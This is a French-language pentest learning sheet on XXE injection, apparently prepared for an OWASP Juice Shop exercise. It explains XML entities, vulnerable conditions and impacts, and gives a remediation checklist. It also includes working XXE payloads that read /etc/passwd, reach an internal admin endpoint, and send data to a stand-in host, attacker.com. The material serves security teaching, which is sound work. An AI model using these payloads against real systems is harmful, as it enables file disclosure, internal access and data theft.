# 🧩 Contextualiser

## 🔍 Présentation de la vulnérabilité (description et principe)


Une **XXE (XML External Entity Injection)** est une vulnérabilité qui survient lorsqu’une application traite des données XML sans désactiver les fonctionnalités avancées du parseur XML (eXtensible Markup Language), notamment la résolution d’entités externes. 

Le XML est un métalangage de balisage, autrement dit, un moyen de formaliser du texte. Il est reconnaissable par son utilisation des chevrons et son extensibilité, permettant ainsi d’ajouter de nouvelles balises. Une entité est, globalement, l’équivalent XML d’une variable et permet de définir des éléments que l’on pourra placer ensuite ailleurs dans le code.

**Exemple d'entité interne**
```xml
<?xml version="1.0"?> 
<!DOCTYPE message [ <!ENTITY signature "Cordialement, L'équipe Support"> ]> 
<message> 
    <body>Merci pour votre message.</body> 
    <footer>&signature;</footer> 
</message>
```
**Exemple d'entité externe qui pointe vers une ressource distante**
```xml
<?xml version="1.0"?> 
<!DOCTYPE note [ <!ENTITY externalText SYSTEM "http://example.com/message.txt"> ]> 
<note> 
     <title>Notification</title> 
     <content>&externalText;</content> 
</note>
```

Un attaquant peut alors injecter une entité XML pointant vers un fichier local, une ressource interne ou un service externe.  
Lorsque le parseur tente de résoudre cette entité, il divulgue des informations sensibles ou interagit avec des systèmes internes.

---

## 📘 Cas où la vulnérabilité apparaît

Une faille XXE apparaît lorsqu’une application :

- utilise un parseur XML avec les paramètres par défaut (entités externes activées)  
- accepte des fichiers XML fournis par l’utilisateur  
- ne valide pas strictement la structure XML reçue  
- ne désactive pas les déclarations `DOCTYPE`  
- traite le XML côté serveur  
- renvoie ou exploite le contenu du XML d’une manière observable  

---

## 🎯 Impacts possibles en contexte réel

Une XXE peut permettre :

- la **divulgation de données confidentielles ou sensibles** comme la lecture de fichiers locaux (ex. `/etc/passwd`, logs, clés privées)  
- un **déni de service** par sur-sollicitation de l'application (bombes XML)  
- une **falsification des requêtes côté serveur (SSRF interne)** (scan de ports, accès à des services internes)  
- une **exfiltration de données** vers un serveur externe  
- une **exécution de code arbitraire** dans certains cas extrêmes  

---

# 🧭 Cartographier

Pour identifier une attaque XXE dans une application, il faut analyser :

- les fonctionnalités acceptant des **fichiers XML** (import/export, API SOAP…)  
- les endpoints backend qui parsent du XML  
- les bibliothèques utilisées pour le parsing  
- la présence de `DOCTYPE` dans les fichiers acceptés  
- les messages d’erreur retournés par le parseur  
- les réponses contenant des données provenant du XML soumis  

---

# 🧪 Tester / Observer / Analyser

## 📦 Structure générale d’un payload XXE

Un payload XXE contient généralement :

1. une déclaration `DOCTYPE`  
2. une entité externe `<!ENTITY xxe SYSTEM "file:///...">`  
3. une utilisation de cette entité dans un champ XML traité par l’application  

Exemple générique :

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>
```

## 🧪 Payloads neutres (non dangereux)

1. Vérifier que le parseur accepte les DOCTYPE
```xml
<?xml version="1.0"?>
<!DOCTYPE test [ <!ENTITY harmless "Hello"> ]>
<test>&harmless;</test>
```
2. Vérifier la résolution d’entités internes
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY check "OK"> ]>
<foo>&check;</foo>
```

## 🚫 Payloads dangereux

1. Lecture de fichier local
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

2. SSRF interne
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://localhost:3000/admin">
]>
<foo>&xxe;</foo>
```

3. Exfiltration vers un serveur externe
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

# ✅ Liste de vérification (optionnel)
[ ] Désactiver la résolution d’entités externes
[ ] Désactiver les déclarations DOCTYPE
[ ] Utiliser un parseur XML sécurisé
[ ] Valider strictement le schéma XML attendu
[ ] Filtrer les fichiers uploadés (MIME, extension, contenu)
[ ] Préférer des formats plus sûrs (JSON)
[ ] Isoler les traitements XML complexes dans une sandbox

# 🏱 Attendus du pentest

## 📣 Présentation du défi

## 🏆 Résolution du défi
* 🔍 démarche d’exploitation (avec preuves/captures)
* 🛡️ mesures de correction côté développeur
* 📝 retour d’expérience / ce qui est à retenir

Dans OWASP Juice Shop, la vulnérabilité apparaît dans la fonctionnalité d’**import de panier**, qui accepte un fichier XML mal validé.
Dans Juice Shop, l’impact principal est la **lecture de fichiers locaux**.
Dans Juice Shop, la cible est l’endpoint d’**import de panier**.